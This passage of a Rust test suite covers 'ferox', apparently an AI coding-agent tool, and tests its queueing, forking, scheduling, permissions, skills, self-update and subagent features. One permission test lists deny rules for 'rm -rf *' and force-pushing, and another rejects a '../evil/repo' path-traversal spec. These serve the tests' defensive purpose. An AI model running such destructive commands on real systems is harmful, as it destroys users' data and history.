    assert!(path.exists(), "worktree harus tercipta di {}", path.display());
    assert!(path.join(".git").exists());

    // create idempotent
    let path2 = wt.create(&sid, &repo).await.unwrap();
    assert_eq!(path, path2);

    let list = wt.list(&repo).await.unwrap();
    assert_eq!(list.len(), 2, "main + worktree: {list:?}");
    assert!(list.iter().any(|w| w.branch == format!("ferox/{sid}")));

    // Menulis di worktree TIDAK mengotori checkout utama (inti isolasi thread).
    fs::write(path.join("a.txt"), "di worktree").unwrap();
    let status_main = String::from_utf8(
        std::process::Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(["status", "--porcelain"])
            .output()
            .unwrap()
            .stdout,
    )
    .unwrap();
    assert!(status_main.trim().is_empty(), "repo utama harus bersih: {status_main}");

    // git menolak menghapus worktree yang masih kotor.
    assert!(wt.remove(&path).await.is_err(), "remove harus ditolak saat kotor");
    fs::write(path.join("a.txt"), "hi").unwrap();
    wt.remove(&path).await.unwrap();
    let list2 = wt.list(&repo).await.unwrap();
    assert_eq!(list2.len(), 1, "worktree harus hilang dari daftar");

    let _ = fs::remove_dir_all(&repo);
    let _ = fs::remove_dir_all(ferox::infrastructure::config::paths::worktrees_dir().join(&sid));
}

#[tokio::test]
async fn durable_queue_roundtrip_and_slash_commands() {
    let sessions = Arc::new(MemSessions(Mutex::new(HashMap::new())));
    let cfg = Arc::new(StubConfig::new());
    let ports = || SessionPorts {
        sessions: sessions.clone(),
        skills: Arc::new(StubSkills),
        skill_registry: Arc::new(StubSkillRegistry),
        project_context: Arc::new(StubCtx),
        fs_tools: Arc::new(StubFs),
        shell: Arc::new(StubShell),
        web: Arc::new(StubWeb),
        config: cfg.clone(),
        updater: Arc::new(StubUpdater),
        worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
    };
    let mut session = AgentSession::new(
        Arc::new(StubLlm(Mutex::new("openai/gpt-4o-mini".into()))),
        "/virtual".into(),
        false,
        ports(),
        None,
        None,
    );

    // 1. /queue add
    let a = dispatch_slash_command(&mut session, "/queue add kerjakan tugas A", Surface::Repl).await;
    let SlashAction::Message { output, .. } = &a else {
        panic!("expected Message, got {a:?}")
    };
    assert!(output.contains("masuk antrean"), "output={output}");
    dispatch_slash_command(&mut session, "/queue add tugas B", Surface::Repl).await;
    dispatch_slash_command(&mut session, "/queue add tugas C", Surface::Repl).await;
    assert_eq!(session.queued_count(), 3);

    // 2. /queue list
    let l = dispatch_slash_command(&mut session, "/queue", Surface::Repl).await;
    let SlashAction::Message { output, .. } = l else {
        panic!("expected Message")
    };
    assert!(output.contains("tugas A") && output.contains("tugas C"), "list={output}");

    // 3. reorder
    assert!(session.queue_move(3, 1));
    assert_eq!(session.queue_snapshot()[0], "tugas C");
    assert!(!session.queue_move(0, 1));

    // 4. durable roundtrip: save → sesi baru → resume memuat antrean (menunggu, tidak auto-jalan)
    session.save(true);
    let id = session.id.clone();
    let mut s2 = AgentSession::new(
        Arc::new(StubLlm(Mutex::new("openai/gpt-4o-mini".into()))),
        "/virtual".into(),
        false,
        ports(),
        None,
        None,
    );
    let res = s2.resume(&id);
    assert!(res.ok, "resume={}", res.reason);
    assert_eq!(res.queued, 3, "antrean harus survive restart");
    assert_eq!(s2.queue_snapshot()[0], "tugas C");

    // 5. /queue run → RunPrompt mem-pop item pertama
    let r = dispatch_slash_command(&mut s2, "/queue run", Surface::Repl).await;
    assert!(
        matches!(r, SlashAction::RunPrompt { ref text, .. } if text == "tugas C"),
        "run={r:?}"
    );
    assert_eq!(s2.queued_count(), 2);

    // 6. remove (valid & invalid)
    assert_eq!(s2.queue_remove(2).as_deref(), Some("tugas B"));
    assert!(s2.queue_remove(9).is_none());
    assert_eq!(s2.queued_count(), 1);

    // 7. clear
    s2.queue_clear();
    assert_eq!(s2.queued_count(), 0);
    let r2 = dispatch_slash_command(&mut s2, "/queue run", Surface::Repl).await;
    assert!(matches!(r2, SlashAction::Message { .. }), "kosong={r2:?}");

    // 8. delegate_task: override provider/model memakai factory; tanpa override → client sesi.
    let via_factory = session
        .delegate_client(Some("deepseek"), Some("deepseek-chat"))
        .await
        .unwrap();
    assert!(via_factory.is_some(), "override harus memakai LlmFactoryPort");
    let inherit = session.delegate_client(None, None).await.unwrap();
    assert!(inherit.is_none(), "tanpa override harus mewarisi client sesi");
}

#[tokio::test]
async fn fork_session_copies_history_and_switches() {
    let sessions = Arc::new(MemSessions(Mutex::new(HashMap::new())));
    let cfg = Arc::new(StubConfig::new());
    let mut session = AgentSession::new(
        Arc::new(StubLlm(Mutex::new("openai/gpt-4o-mini".into()))),
        "/virtual".into(),
        false,
        SessionPorts {
            sessions: sessions.clone(),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: cfg.clone(),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    session.messages.push(ChatMessage::user("t1"));
    session
        .messages
        .push(ChatMessage::assistant(Some("a1".to_string()), None));
    session.messages.push(ChatMessage::user("t2"));
    session.enqueue("antrean ikut fork");
    let old_id = session.id.clone();
    // Dunia nyata: sesi asli sudah tersimpan oleh autosave per-turn.
    session.save(true);

    // Fork sampai akhir turn 1 → potong sebelum user message ke-2.
    let new_id = session.fork(Some(1)).unwrap();
    assert_ne!(new_id, old_id, "fork harus punya id baru");
    assert_eq!(session.id, new_id, "sesi aktif berpindah ke fork");
    assert_eq!(session.messages.len(), 3, "system + t1 + a1");
    assert_eq!(session.messages[1].content.as_deref(), Some("t1"));

    // Sesi asli tetap utuh di repo; fork tersimpan juga.
    {
        let map = sessions.0.lock().unwrap();
        assert!(map.contains_key(&old_id), "sesi asli tetap tersimpan");
        assert!(map.contains_key(&new_id), "fork tersimpan");
    }

    // Fork penuh dari fork → seluruh riwayat ikut.
    let full_id = session.fork(None).unwrap();
    assert_eq!(session.messages.len(), 3);
    assert!(sessions.0.lock().unwrap().contains_key(&full_id));

    // Fork ke nomor turn yang melebihi isi → seluruh riwayat.
    session.fork(Some(99)).unwrap();
    assert_eq!(session.messages.len(), 3);
}

#[tokio::test]
async fn run_turn_saves_pending_resume_on_usage_limit() {
    let cfg = Arc::new(StubConfig::new());
    let reset_at = chrono::Utc::now().timestamp_millis() + 3_600_000;
    let mut session = AgentSession::new(
        Arc::new(StubLimitLlm { reset_at }),
        "/virtual".into(),
        false,
        SessionPorts {
            sessions: Arc::new(MemSessions(Mutex::new(HashMap::new()))),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: cfg.clone(),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    let mut confirm = |_: String| {
        Box::pin(async { true }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>
    };
    let mut on_ev = |_: TurnEvent| {};

    let out = run_turn(&mut session, "coba kirim", false, false, &mut confirm, &mut on_ev).await;
    assert!(out.is_err(), "turn harus gagal karena limit");

    let pending = cfg.load_pending_resume();
    let p = pending.expect("intent auto-resume harus tersimpan");
    assert_eq!(p.prompt, "coba kirim");
    assert_eq!(p.session_id, session.id);
    assert_eq!(p.resume_at, reset_at);
    assert!(p.resume_at > chrono::Utc::now().timestamp_millis());

    // Reset intent (simulasi dibatalkan/dihapus) → tidak ada lagi.
    cfg.save_pending_resume(&None);
    assert!(cfg.load_pending_resume().is_none());
}

#[tokio::test]
async fn schedule_slash_commands_add_list_run_remove() {
    let cfg = Arc::new(StubConfig::new());
    let mut session = AgentSession::new(
        Arc::new(StubLlm(Mutex::new("openai/gpt-4o-mini".into()))),
        "/virtual".into(),
        false,
        SessionPorts {
            sessions: Arc::new(MemSessions(Mutex::new(HashMap::new()))),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: cfg.clone(),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );

    // add valid
    let a = dispatch_slash_command(&mut session, "/schedule add \"every 15m\" cek CI", Surface::Repl)
        .await;
    let SlashAction::Message { output, .. } = a else {
        panic!("expected Message")
    };
    assert!(output.contains("ditambahkan"), "add={output}");
    assert_eq!(cfg.load_schedules().len(), 1);
    assert_eq!(cfg.load_schedules()[0].prompt, "cek CI");

    // add invalid spec
    let bad = dispatch_slash_command(&mut session, "/schedule add \"ngaco\" x", Surface::Repl).await;
    let SlashAction::Message { output, .. } = bad else {
        panic!("expected Message")
    };
    assert!(output.contains("tidak valid"), "bad={output}");
    assert_eq!(cfg.load_schedules().len(), 1);

    // list
    let l = dispatch_slash_command(&mut session, "/schedule", Surface::Repl).await;
    let SlashAction::Message { output, .. } = l else {
        panic!("expected Message")
    };
    assert!(output.contains("every 15m") && output.contains("cek CI"), "list={output}");

    // run → RunPrompt dengan prompt tugas
    let r = dispatch_slash_command(&mut session, "/schedule run 1", Surface::Repl).await;
    assert!(
        matches!(r, SlashAction::RunPrompt { ref text, .. } if text == "cek CI"),
        "run={r:?}"
    );

    // remove
    let rm = dispatch_slash_command(&mut session, "/schedule remove 1", Surface::Repl).await;
    let SlashAction::Message { output, .. } = rm else {
        panic!("expected Message")
    };
    assert!(output.contains("dihapus"), "rm={output}");
    assert!(cfg.load_schedules().is_empty());
}

#[tokio::test]
async fn maturity_permissions_gitignore_fuzzy_edit_and_parallel_tools() {
    // 1. Permission rules (deny selalu menang atas allow + wildcard)
    let rules = PermissionRules {
        allow: vec!["cargo *".into(), "git push origin main".into()],
        deny: vec!["rm -rf *".into(), "git push --force*".into()],
    };
    assert!(matches_command_pattern("cargo test --lib", "cargo *"));
    assert_eq!(evaluate_bash_permission("cargo test", &rules), PermissionDecision::Allow);
    assert!(matches!(
        evaluate_bash_permission("rm -rf /tmp/foo", &rules),
        PermissionDecision::Deny(_)
    ));
    assert!(matches!(
        evaluate_bash_permission("git push --force origin main", &rules),
        PermissionDecision::Deny(_)
    ));
    assert_eq!(evaluate_bash_permission("sudo id", &rules), PermissionDecision::Ask);

    // 2. Context window & pressure gauge
    assert_eq!(estimate_context_window("gemini-2.5-flash"), 1_000_000);
    assert_eq!(estimate_context_window("claude-sonnet-4-5"), 200_000);
    let (_, win, pct) = context_pressure(&[ChatMessage::user("halo")], "gpt-4o-mini");
    assert_eq!(win, 128_000);
    assert!(pct <= 1);

    // 3. `.gitignore`-aware glob/grep/list_workspace_files + whitespace-tolerant edit_file
    let tmp = std::env::temp_dir().join(format!("ferox-mature-{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(tmp.join(".git")).unwrap();
    fs::write(tmp.join(".gitignore"), "ignored.log\nbuild_out/\n").unwrap();
    fs::write(tmp.join("ignored.log"), "rahasia-diabaikan\n").unwrap();
    fs::create_dir_all(tmp.join("build_out")).unwrap();
    fs::write(tmp.join("build_out/out.txt"), "rahasia-build\n").unwrap();
    fs::write(
        tmp.join("sample.rs"),
        "fn main() {\n    let x = 1;\n    let y = 2;\n}\n",
    )
    .unwrap();

    let fs_tools = StdFsTools;
    let listed = fs_tools.list_workspace_files(&tmp, 100);
    assert!(listed.iter().any(|f| f == "sample.rs"), "listed={listed:?}");
    assert!(!listed.iter().any(|f| f.contains("ignored.log")));
    assert!(!listed.iter().any(|f| f.contains("build_out")));

    let grep_out = fs_tools.grep(&json!({"pattern": "rahasia"}), &tmp).unwrap();
    assert_eq!(grep_out, "(no matches)");

    // Fuzzy whitespace edit (indent berbeda 2 spasi vs 4 spasi tapi unik)
    let mut yes_confirm = |_: String| Box::pin(async { true }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>;
    let edit_res = fs_tools
        .edit_file(
            &json!({
                "path": "sample.rs",
                "old_string": "  let x = 1;\n  let y = 2;",
                "new_string": "  let x = 10;\n  let y = 20;"
            }),
            &tmp,
            ferox::domain::policy::security::PermissionMode::Supervised,
            &mut yes_confirm,
            None,
        )
        .await
        .unwrap();
    assert!(edit_res.contains("whitespace-tolerant match"), "edit_res={edit_res}");
    let after = fs::read_to_string(tmp.join("sample.rs")).unwrap();
    assert!(after.contains("    let x = 10;\n    let y = 20;"), "after={after}");

    // 4. Parallel read-only tool calls (>1 read_file dalam 1 ronde)
    struct ParallelLlm;
    #[async_trait]
    impl LlmPort for ParallelLlm {
        fn base_url(&self) -> &str { "http://fake" }
        fn model(&self) -> String { "gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(
            &self,
            messages: &[ChatMessage],
            _: Option<&[Value]>,
            _: bool,
            _: Option<EventCallback<'_>>,
        ) -> Result<(ChatMessage, UsageRecord)> {
            let tool_results: Vec<&str> = messages
                .iter()
                .filter(|m| m.role == "tool")
                .filter_map(|m| m.content.as_deref())
                .collect();
            if tool_results.len() >= 2 {
                return Ok((
                    ChatMessage::assistant(Some(tool_results.join("+")), None),
                    UsageRecord::default(),
                ));
            }
            Ok((
                ChatMessage::assistant(
                    None,
                    Some(vec![
                        ToolCall {
                            id: "p1".into(),
                            call_type: "function".into(),
                            function: ToolFunction {
                                name: "read_file".into(),
                                arguments: "{\"path\":\"a.txt\"}".into(),
                            },
                        },
                        ToolCall {
                            id: "p2".into(),
                            call_type: "function".into(),
                            function: ToolFunction {
                                name: "read_file".into(),
                                arguments: "{\"path\":\"b.txt\"}".into(),
                            },
                        },
                    ]),
                ),
                UsageRecord::default(),
            ))
        }
        async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> { Ok(vec![]) }
    }

    let mut par_session = AgentSession::new(
        Arc::new(ParallelLlm),
        tmp.clone(),
        false,
        SessionPorts {
            sessions: Arc::new(MemSessions(Mutex::new(HashMap::new()))),
            skills: Arc::new(ferox::infrastructure::skills::file_skill_repo::FileSkillRepo),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: Arc::new(StubConfig::new()),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    let mut saw_parallel_status = false;
    let mut final_msg = String::new();
    let mut on_ev = |ev: TurnEvent| match ev {
        TurnEvent::Status(s) if s.contains("paralel") => saw_parallel_status = true,
        TurnEvent::AssistantMessage { content: Some(t), .. } => final_msg = t,
        _ => {}
    };
    let out = run_turn(&mut par_session, "baca 2 file", false, false, &mut yes_confirm, &mut on_ev)
        .await
        .unwrap();
    assert!(out.converged);
    assert!(saw_parallel_status, "harus memicu eksekusi paralel untuk >1 read-only tool");
    assert_eq!(final_msg, "isi(a.txt)+isi(b.txt)");

    // 5. Built-in 20 expert default skills selalu tersedia di folder kosong, mendalam, & bisa di-override lokal
    let skill_repo = ferox::infrastructure::skills::file_skill_repo::FileSkillRepo;
    let empty_dir = tmp.join("empty_ws");
    fs::create_dir_all(&empty_dir).unwrap();
    let default_skills = skill_repo.discover(&empty_dir);
    for expected in [
        "ai-agent-engineering",
        "api-design",
        "architecture-ddd",
        "ci-cd-devops",
        "code-review",
        "codebase-scout",
        "concurrency-async",
        "database-sql",
        "debugging",
        "documentation",
        "frontend-ui",
        "git-workflow",
        "long-jobs",
        "migration-upgrade",
        "observability-sre",
        "performance",
        "planning-spec",
        "refactor-clean",
        "security-audit",
        "tdd-testing",
    ] {
        let skill = default_skills
            .iter()
            .find(|s| s.name == expected && s.source == "built-in")
            .unwrap_or_else(|| panic!("default skill {expected} harus tersedia bawaan"));
        assert!(
            skill.body.lines().count() >= 45 && skill.body.contains("## "),
            "default skill {expected} harus berupa playbook expert mendalam (bukan stub singkat)"
        );
        assert!(
            skill.description.chars().count() <= 200,
            "deskripsi skill {expected} melebihi 200 karakter sehingga terpotong di katalog"
        );
    }
    fs::create_dir_all(empty_dir.join("skills/debugging")).unwrap();
    fs::write(
        empty_dir.join("skills/debugging/SKILL.md"),
        "---\nname: debugging\ndescription: Custom local debugging\n---\nBody lokal\n",
    )
    .unwrap();
    let overridden = skill_repo.load(&empty_dir, "debugging").unwrap();
    assert!(overridden.contains("Body lokal"));

    // 6. Integrasi skills.sh: parse_skill_spec + auto-discover `.agents/skills/` + `/skills find` & `/skills add`
    use ferox::infrastructure::skills::skills_sh_registry::parse_skill_spec;
    let (u1, f1) = parse_skill_spec("vercel-labs/agent-skills/vercel-react-best-practices").unwrap();
    assert_eq!(u1, "https://github.com/vercel-labs/agent-skills.git");
    assert_eq!(f1.as_deref(), Some("vercel-react-best-practices"));
    let (u2, f2) = parse_skill_spec("https://www.skills.sh/owner/repo/my-skill").unwrap();
    assert_eq!(u2, "https://github.com/owner/repo.git");
    assert_eq!(f2.as_deref(), Some("my-skill"));
    assert!(parse_skill_spec("../evil/repo").is_err());

    fs::create_dir_all(empty_dir.join(".agents/skills/community-react")).unwrap();
    fs::write(
        empty_dir.join(".agents/skills/community-react/SKILL.md"),
        "---\nname: community-react\ndescription: From skills.sh\n---\nReact rules\n",
    )
    .unwrap();
    assert!(skill_repo
        .discover(&empty_dir)
        .iter()
        .any(|s| s.name == "community-react"));

    match dispatch_slash_command(&mut par_session, "/skills find react", Surface::Tui).await {
        SlashAction::SkillSearchPrompt { results, .. } => {
            assert_eq!(results[0].name, "react-best-practices");
        }
        other => panic!("expected SkillSearchPrompt, got {other:?}"),
    }
    match dispatch_slash_command(&mut par_session, "/skills add vercel-labs/agent-skills", Surface::Repl).await {
        SlashAction::Message { output, .. } => assert!(output.contains("terpasang")),
        other => panic!("expected install success message, got {other:?}"),
    }

    // 7. Auto-update notifier & self-update: SemVer, NIST SHA-256, `/update check`, & `/update`
    assert!(is_newer_version("0.2.2", "v0.2.3"));
    assert!(is_newer_version("0.2.9", "v0.10.0"));
    assert!(!is_newer_version("0.2.3", "v0.2.3"));
    assert!(!is_newer_version("0.2.3", "v0.3.0-beta.1"));
    assert_eq!(
        sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        sha256_hex(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    let sums = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad  ferox-aarch64-apple-darwin.tar.gz\n";
    assert_eq!(
        extract_expected_sha256(sums, "ferox-aarch64-apple-darwin.tar.gz").as_deref(),
        Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
    );
    match dispatch_slash_command(&mut par_session, "/update check", Surface::Tui).await {
        SlashAction::Message { output, .. } => assert!(output.contains("v9.9.9")),
        other => panic!("expected /update check message, got {other:?}"),
    }
    match dispatch_slash_command(&mut par_session, "/update", Surface::Tui).await {
        SlashAction::Message { output, .. } => assert!(output.contains("Berhasil memperbarui ferox")),
        other => panic!("expected /update outcome, got {other:?}"),
    }

    // 8. Aktivasi skill ke system prompt (`[★ AKTIF]`), `/skills off`, & fallback live search `skills.sh` di `/skills`
    match dispatch_slash_command(&mut par_session, "/skills debugging", Surface::Tui).await {
        SlashAction::Message { output, .. } => assert!(output.contains("AKTIF")),
        other => panic!("expected skill activation message, got {other:?}"),
    }
    assert!(par_session.is_skill_active("debugging"));
    assert!(
        par_session.messages[0]
            .content
            .as_deref()
            .unwrap()
            .contains("<skill name=\"debugging\">"),
        "skill aktif harus langsung disuntikkan ke system prompt"
    );
    match dispatch_slash_command(&mut par_session, "/skills off", Surface::Tui).await {
        SlashAction::Message { output, .. } => assert!(output.contains("dinonaktifkan")),
        other => panic!("expected skill deactivation message, got {other:?}"),
    }
    assert!(!par_session.is_skill_active("debugging"));
    assert!(!par_session.messages[0]
        .content
        .as_deref()
        .unwrap()
        .contains("<skill name=\"debugging\">"));

    // Ketik nama skill yang belum ada lokal (`/skills soft`) → otomatis buka hasil pencarian skills.sh!
    match dispatch_slash_command(&mut par_session, "/skills soft", Surface::Tui).await {
        SlashAction::SkillSearchPrompt { query, results, .. } => {
            assert_eq!(query, "soft");
            assert_eq!(results[0].name, "soft-best-practices");
        }
        other => panic!("expected automatic SkillSearchPrompt fallback, got {other:?}"),
    }

    // Di modal `/skills`, ketikan `soft` tanpa hasil lokal selalu memunculkan opsi `__skills_sh_find__:soft`
    use ferox::interfaces::tui::ui::{ListPickerState, PickerKind};
    let skill_picker = ListPickerState {
        kind: PickerKind::Skill,
        title: "Skill".into(),
        allow_literal: false,
        items: vec![],
        filter: "soft".into(),
        index: 0,
    };
    let filtered_items = skill_picker.filtered();
    assert_eq!(filtered_items.len(), 1);
    assert_eq!(filtered_items[0].id, "__skills_sh_find__:soft");

    // 9. Unlimited tool rounds (default max_rounds = 0): 45 ronde produktif selesai tuntas,
    //    sedangkan batas eksplisit (max_rounds = 3) & error identik 4x berturut-turut tetap bekerja.
    assert_eq!(par_session.max_rounds, 0, "default max_rounds harus unlimited (0)");
    struct LongProductiveLlm(Mutex<usize>);
    #[async_trait]
    impl LlmPort for LongProductiveLlm {
        fn base_url(&self) -> &str { "memory://long" }
        fn model(&self) -> String { "openai/gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(&self, _: &[ChatMessage], _: Option<&[Value]>, _: bool, _: Option<EventCallback<'_>>) -> Result<(ChatMessage, UsageRecord)> {
            let mut step = self.0.lock().unwrap();
            *step += 1;
            if *step <= 45 {
                return Ok((
                    ChatMessage::assistant(
                        None,
                        Some(vec![ToolCall {
                            id: format!("c{}", *step),
                            call_type: "function".into(),
                            function: ToolFunction {
                                name: "read_file".into(),
                                arguments: format!("{{\"path\":\"file_{}.txt\"}}", *step),
                            },
                        }]),
                    ),
                    UsageRecord::default(),
                ));
            }
            Ok((ChatMessage::assistant(Some("selesai 45 ronde!".into()), None), UsageRecord::default()))
        }
        async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> { Ok(vec![]) }
    }
    let mut long_session = AgentSession::new(
        Arc::new(LongProductiveLlm(Mutex::new(0))),
        tmp.clone(),
        false,
        SessionPorts {
            sessions: Arc::new(MemSessions(Mutex::new(HashMap::new()))),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: Arc::new(StubConfig::new()),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    let mut saw_unlimited_round_event = false;
    let mut long_ev = |ev: TurnEvent| {
        if let TurnEvent::RoundStart { round: 1, max_rounds: 0 } = ev {
            saw_unlimited_round_event = true;
        }
    };
    let long_out = run_turn(&mut long_session, "buat 45 file", false, false, &mut yes_confirm, &mut long_ev)
        .await
        .unwrap();
    assert!(long_out.converged, "45 ronde produktif harus selesai tuntas pada mode unlimited");
    assert_eq!(long_out.rounds, 46);
    assert!(saw_unlimited_round_event);

    // Batas eksplisit max_rounds = 3 tetap menghormati cap pengguna
    long_session.max_rounds = 3;
    let mut capped_hit = 0usize;
    let mut cap_ev = |ev: TurnEvent| {
        if let TurnEvent::MaxRounds(m) = ev {
            capped_hit = m;
        }
    };
    struct AlwaysToolLlm;
    #[async_trait]
    impl LlmPort for AlwaysToolLlm {
        fn base_url(&self) -> &str { "memory://cap" }
        fn model(&self) -> String { "openai/gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(&self, _: &[ChatMessage], _: Option<&[Value]>, _: bool, _: Option<EventCallback<'_>>) -> Result<(ChatMessage, UsageRecord)> {
            Ok((
                ChatMessage::assistant(
                    None,
                    Some(vec![ToolCall {
                        id: "cap".into(),
                        call_type: "function".into(),
                        function: ToolFunction {
                            name: "read_file".into(),
                            arguments: "{\"path\":\"a.txt\"}".into(),
                        },
                    }]),
                ),
                UsageRecord::default(),
            ))
        }
        async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> { Ok(vec![]) }
    }
    long_session.client = Arc::new(AlwaysToolLlm);
    let cap_out = run_turn(&mut long_session, "uji cap", false, false, &mut yes_confirm, &mut cap_ev)
        .await
        .unwrap();
    assert!(!cap_out.converged);
    assert_eq!(capped_hit, 3);

    struct StuckErrorLlm;
    #[async_trait]
    impl LlmPort for StuckErrorLlm {
        fn base_url(&self) -> &str { "memory://stuck" }
        fn model(&self) -> String { "openai/gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(&self, _: &[ChatMessage], _: Option<&[Value]>, _: bool, _: Option<EventCallback<'_>>) -> Result<(ChatMessage, UsageRecord)> {
            Ok((
                ChatMessage::assistant(
                    None,
                    Some(vec![ToolCall {
                        id: "err".into(),
                        call_type: "function".into(),
                        function: ToolFunction {
                            name: "skill".into(),
                            arguments: "{\"name\":\"skill-tidak-ada\"}".into(),
                        },
                    }]),
                ),
                UsageRecord::default(),
            ))
        }
        async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> { Ok(vec![]) }
    }
    let mut stuck_session = AgentSession::new(
        Arc::new(StuckErrorLlm),
        tmp.clone(),
        false,
        SessionPorts {
            sessions: Arc::new(MemSessions(Mutex::new(HashMap::new()))),
            skills: Arc::new(StubSkills),
            skill_registry: Arc::new(StubSkillRegistry),
            project_context: Arc::new(StubCtx),
            fs_tools: Arc::new(StubFs),
            shell: Arc::new(StubShell),
            web: Arc::new(StubWeb),
            config: Arc::new(StubConfig::new()),
            updater: Arc::new(StubUpdater),
            worktrees: Arc::new(StubWorktree),
            llm_factory: Arc::new(StubLlmFactory),
        },
        None,
        None,
    );
    let mut noop_ev = |_: TurnEvent| {};
    let stuck_out = run_turn(&mut stuck_session, "loop rusak", false, false, &mut yes_confirm, &mut noop_ev)
        .await
        .unwrap();
    assert!(!stuck_out.converged);
    assert_eq!(stuck_out.rounds, 4, "error identik 4x beruntun harus dihentikan di ronde ke-4");

    // 10. Auto-compact tengah giliran pada giliran multi-turn raksasa menjaga urutan role tetap sah
    let mut big_msgs = vec![
        ChatMessage::system("sys"),
        ChatMessage::user("old turn"),
        ChatMessage::assistant(Some("ok".into()), None),
        ChatMessage::user("bangun fitur besar"),
    ];
    for i in 0..14 {
        big_msgs.push(ChatMessage::assistant(
            None,
            Some(vec![ToolCall {
                id: format!("m{i}"),
                call_type: "function".into(),
                function: ToolFunction {
                    name: "read_file".into(),
                    arguments: "{\"path\":\"x.txt\"}".into(),
                },
            }]),
        ));
        big_msgs.push(ChatMessage::tool(format!("m{i}"), format!("konten langkah {i}")));
    }
    struct CompactStubLlm;
    #[async_trait]
    impl LlmPort for CompactStubLlm {
        fn base_url(&self) -> &str { "memory://compact" }
        fn model(&self) -> String { "gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(&self, _: &[ChatMessage], _: Option<&[Value]>, _: bool, _: Option<EventCallback<'_>>) -> Result<(ChatMessage, UsageRecord)> {
            Ok((
                ChatMessage::assistant(Some("Ringkasan progres 0..5 selesai.".into()), None),
                UsageRecord::default(),
            ))
        }
        async fn fetch_models(&self, _: Option<&str>) -> Result<Vec<String>> { Ok(vec![]) }
    }
    let compact_res = ferox::application::compact_history::compact_messages(
        &CompactStubLlm,
        &mut big_msgs,
        "",
        2,
    )
    .await
    .unwrap();
    assert!(compact_res.compacted);
    assert!(compact_res.after_count < compact_res.before_count);
    assert_eq!(big_msgs[0].role, "system");
    assert_eq!(big_msgs[1].role, "user");
    assert!(big_msgs[1].content.as_deref().unwrap().contains("bangun fitur besar"));
    assert_eq!(big_msgs[2].role, "assistant");

    // 11. Subagent (parallel explorer + reviewer, isolated worker with checkpoint, & anti-rekursi)
    use ferox::application::tool_registry::{builtin_tool_defs, subagent_tool_defs};
    assert!(builtin_tool_defs()
        .iter()
        .any(|d| d["function"]["name"] == "subagent"));
    assert!(!subagent_tool_defs(true, None)
        .iter()
        .any(|d| d["function"]["name"] == "subagent"));
    assert!(!subagent_tool_defs(false, None)
        .iter()
        .any(|d| d["function"]["name"] == "subagent"));

    struct SubagentOrchestratorLlm;
    #[async_trait]
    impl LlmPort for SubagentOrchestratorLlm {
        fn base_url(&self) -> &str { "memory://subagent" }
        fn model(&self) -> String { "openai/gpt-4o-mini".into() }
        fn set_model(&self, _: String) {}
        async fn chat(
            &self,
            messages: &[ChatMessage],
            _tools: Option<&[Value]>,
            _: bool,
            _: Option<EventCallback<'_>>,
        ) -> Result<(ChatMessage, UsageRecord)> {
            let sys = messages.first().and_then(|m| m.content.as_deref()).unwrap_or("");
            let u = UsageRecord {
                prompt_tokens: 10,
                completion_tokens: 5,
                total_tokens: 15,
                estimated: false,
            };
            if sys.contains("EXPLORER subagent") {
                if messages.last().map(|m| m.role.as_str()) == Some("tool") {
                    return Ok((
                        ChatMessage::assistant(Some("explorer menemukan kode auth".into()), None),
                        u,
                    ));
                }
                return Ok((
                    ChatMessage::assistant(
                        None,
                        Some(vec![ToolCall {
                            id: "ex1".into(),
                            call_type: "function".into(),
                            function: ToolFunction {
                                name: "read_file".into(),
                                arguments: "{\"path\":\"a.txt\"}".into(),
                            },
                        }]),
                    ),
                    u,
                ));
            }
            if sys.contains("REVIEWER subagent") {
                return Ok((
